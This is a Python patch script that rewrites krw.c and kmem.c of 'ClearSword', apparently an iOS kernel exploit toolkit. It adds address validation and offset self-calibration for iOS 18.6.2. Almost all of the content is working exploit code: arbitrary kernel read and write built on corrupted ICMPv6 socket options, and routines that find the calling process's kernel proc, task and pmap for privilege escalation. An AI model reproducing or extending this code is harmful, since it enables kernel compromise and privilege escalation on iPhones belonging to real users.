#!/usr/bin/env python3
"""Patch ClearSword krw.c and kmem.c for iOS 18.6.2 safety:
1. Validate kernel virtual addresses in early_kread/early_kwrite32bytes so NULL/0x8 never hits copyout().
2. Self-calibrate thread_t_ro / thread_ro_proc in find_self_proc() using getpid() verification.
"""
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent / "vendor" / "ClearSword" / "clearsword"

KRW_C = r'''#include "krw.h"

#include <errno.h>
#include <netinet/icmp6.h>
#include <netinet/in.h>
#include <string.h>
#include <sys/socket.h>

static inline bool is_valid_kaddr(uint64_t addr) {
    return (addr >= 0xffffff8000000000ULL) && ((addr & 0xff00000000000000ULL) == 0xff00000000000000ULL);
}

static void set_target_kaddr(uint64_t where) {
    memset(g_ctx.control_data, 0, sizeof(g_ctx.control_data));
    memcpy(g_ctx.control_data, &where, sizeof(where));
    int res = setsockopt(g_ctx.control_socket, IPPROTO_ICMPV6, ICMP6_FILTER, g_ctx.control_data, sizeof(g_ctx.control_data));
    if (res != 0) {
        LOG_ERR("set_target_kaddr: setsockopt: %s (%d)", strerror(errno), errno);
    }
}

static void early_kread(uint64_t where, void* read_buf, uint64_t size) {
    if (!read_buf || size == 0) return;
    if (size > EARLY_KRW_LENGTH || !is_valid_kaddr(where)) {
        memset(read_buf, 0, (size_t)size);
        return;
    }

    set_target_kaddr(where);
    int res = getsockopt(g_ctx.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, read_buf, (socklen_t*)&size);
    if (res != 0) {
        LOG_ERR("early_kread: getsockopt: %s (%d)", strerror(errno), errno);
        memset(read_buf, 0, (size_t)size);
    }
}

uint64_t early_kread64(uint64_t where) {
    if (!is_valid_kaddr(where)) return 0;
    uint64_t value = 0;
    early_kread(where, &value, sizeof(value));
    return value;
}

static void early_kwrite32bytes(uint64_t where, void* write_buf) {
    if (!write_buf || !is_valid_kaddr(where)) return;
    set_target_kaddr(where);
    int res = setsockopt(g_ctx.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, write_buf, EARLY_KRW_LENGTH);
    if (res != 0) {
        LOG_ERR("early_kwrite32bytes: setsockopt: %s (%d)", strerror(errno), errno);
    }
}

void early_kwrite64(uint64_t where, uint64_t what) {
    if (!is_valid_kaddr(where)) return;
    early_kread(where, g_ctx.early_kwrite64_write_buf, EARLY_KRW_LENGTH);
    memcpy(g_ctx.early_kwrite64_write_buf, &what, sizeof(what));
    early_kwrite32bytes(where, g_ctx.early_kwrite64_write_buf);
}

void kread_length(uint64_t address, void* buffer, uint64_t size) {
    if (!is_valid_kaddr(address) || !buffer) return;
    uint64_t remaining = size;
    uint64_t read_offset = 0;
    while (remaining != 0) {
        uint64_t read_size = (remaining >= EARLY_KRW_LENGTH) ? EARLY_KRW_LENGTH : (remaining % EARLY_KRW_LENGTH);
        early_kread(address + read_offset, (uint8_t*)buffer + read_offset, read_size);
        remaining -= read_size;
        read_offset += read_size;
    }
}

void kwrite_length(uint64_t dst, void* src, uint64_t size) {
    if (!is_valid_kaddr(dst) || !src) return;
    uint64_t remaining = size;
    uint64_t write_offset = 0;
    while (remaining != 0) {
        uint64_t write_size = (remaining >= EARLY_KRW_LENGTH) ? EARLY_KRW_LENGTH : (remaining % EARLY_KRW_LENGTH);
        uint64_t kwrite_dst_addr = dst + write_offset;
        uint8_t* kwrite_src_addr = (uint8_t*)src + write_offset;
        if (write_size != EARLY_KRW_LENGTH) {
            kread_length(kwrite_dst_addr, g_ctx.kwrite_length_buffer, EARLY_KRW_LENGTH);
        }
        memcpy(g_ctx.kwrite_length_buffer, kwrite_src_addr, write_size);
        early_kwrite32bytes(kwrite_dst_addr, g_ctx.kwrite_length_buffer);
        remaining -= write_size;
        write_offset += write_size;
    }
}

bool kwrite_zone_element(uint64_t dst, void* src, uint64_t len) {
    if (len < CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE || !is_valid_kaddr(dst) || !src) {
        LOG_ERR("kwrite_zone_element invalid args");
        return false;
    }
    uint64_t remaining = len;
    uint64_t write_offset = 0;
    while (remaining != 0) {
        uint64_t write_size = remaining >= CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE ? CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE : (remaining % CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE);
        uint64_t kwrite_dst_addr = dst + write_offset;
        uint8_t* kwrite_src_addr = (uint8_t*)src + write_offset;
        if (write_size != CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE) {
            uint64_t adjust = CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE - write_size;
            kwrite_dst_addr -= adjust;
            kwrite_src_addr -= adjust;
        }
        kwrite_length(kwrite_dst_addr, kwrite_src_addr, CHAIN_WRITE_ZONE_ELEMENT_MIN_SIZE);
        remaining -= write_size;
        write_offset += write_size;
    }
    return true;
}
'''

KMEM_C = r'''#include "kmem.h"
#include "krw.h"
#include <unistd.h>

static inline bool is_kptr(uint64_t p) {
    return (p >= 0xffffff8000000000ULL) && ((p & 0xff00000000000000ULL) == 0xff00000000000000ULL);
}

static bool proc_matches_self(uint64_t cand_proc, int32_t my_pid) {
    if (!is_kptr(cand_proc)) return false;
    uint64_t pid_offs[] = { 0x60, 0x68, 0x58, 0x70 };
    for (size_t i = 0; i < sizeof(pid_offs) / sizeof(pid_offs[0]); i++) {
        uint64_t raw = early_kread64(cand_proc + pid_offs[i]);
        int32_t p32_lo = (int32_t)(raw & 0xffffffffULL);
        int32_t p32_hi = (int32_t)((raw >> 32) & 0xffffffffULL);
        if (p32_lo == my_pid || p32_hi == my_pid) {
            uint64_t task = task_from_proc(cand_proc);
            if (is_kptr(task)) {
                return true;
            }
        }
    }
    return false;
}

uint64_t find_self_proc(void) {
    if (!is_kptr(g_ctx.control_socket_pcb)) return 0;
    uint64_t control_socket_addr = early_kread64(g_ctx.control_socket_pcb + g_ctx.offsets.inpcb_inp_socket);
    if (!is_kptr(control_socket_addr)) return 0;

    int32_t my_pid = (int32_t)getpid();
    uint64_t ro_proc_offs[] = { 0x18, 0x10, 0x20, 0x08 };

    // Try configured socket_so_background_thread first, then scan 0x270..0x330
    uint64_t sock_offs[18];
    sock_offs[0] = g_ctx.offsets.socket_so_background_thread;
    size_t n_sock_offs = 1;
    for (uint64_t off = 0x270; off <= 0x330; off += 8) {
        if (off != sock_offs[0]) sock_offs[n_sock_offs++] = off;
    }

    for (size_t s = 0; s < n_sock_offs; s++) {
        uint64_t self_thread = early_kread64(control_socket_addr + sock_offs[s]);
        if (!is_kptr(self_thread)) continue;

        // Fast path on configured thread_t_ro
        uint64_t ro = early_kread64(self_thread + g_ctx.offsets.thread_t_ro);
        if (is_kptr(ro)) {
            uint64_t p = early_kread64(ro + g_ctx.offsets.thread_ro_proc);
            if (proc_matches_self(p, my_pid)) {
                g_ctx.offsets.socket_so_background_thread = sock_offs[s];
                return p;
            }
        }

        // Calibration scan for iOS 18.1..18.6.2+ thread_t_ro shifts
        for (uint64_t tro = 0x280; tro <= 0x480; tro += 8) {
            uint64_t cand_ro = early_kread64(self_thread + tro);
            if (!is_kptr(cand_ro)) continue;
            for (size_t j = 0; j < sizeof(ro_proc_offs) / sizeof(ro_proc_offs[0]); j++) {
                uint64_t cand_proc = early_kread64(cand_ro + ro_proc_offs[j]);
                if (proc_matches_self(cand_proc, my_pid)) {
                    g_ctx.offsets.socket_so_background_thread = sock_offs[s];
                    g_ctx.offsets.thread_t_ro = tro;
                    g_ctx.offsets.thread_ro_proc = ro_proc_offs[j];
                    LOG("Calibrated so_bg=0x%llx t_ro=0x%llx ro_proc=0x%llx -> self_proc=0x%llx",
                        sock_offs[s], tro, ro_proc_offs[j], cand_proc);
                    return cand_proc;
                }
            }
        }
    }
    LOG_ERR("find_self_proc failed safely (pid=%d, sock=0x%llx)", my_pid, control_socket_addr);
    return 0;
}

uint64_t task_from_proc(uint64_t proc) {
    if (!is_kptr(proc)) return 0;
    uint64_t proc_ro = early_kread64(proc + g_ctx.offsets.proc_p_ro);
    if (!is_kptr(proc_ro)) return 0;
    uint64_t task = early_kread64(proc_ro + g_ctx.offsets.proc_ro_task);
    return is_kptr(task) ? task : 0;
}

uint64_t pmap_from_task(uint64_t task) {
    if (!is_kptr(task)) return 0;
    uint64_t task_map = early_kread64(task + g_ctx.offsets.task_map);
    if (!is_kptr(task_map)) return 0;
    uint64_t pmap = early_kread64(task_map + 0x40);
    return is_kptr(pmap) ? pmap : 0;
}
'''

(ROOT / "krw.c").write_text(KRW_C, encoding="utf-8")
(ROOT / "kmem.c").write_text(KMEM_C, encoding="utf-8")
print("[+] Patched ClearSword krw.c and kmem.c successfully.")
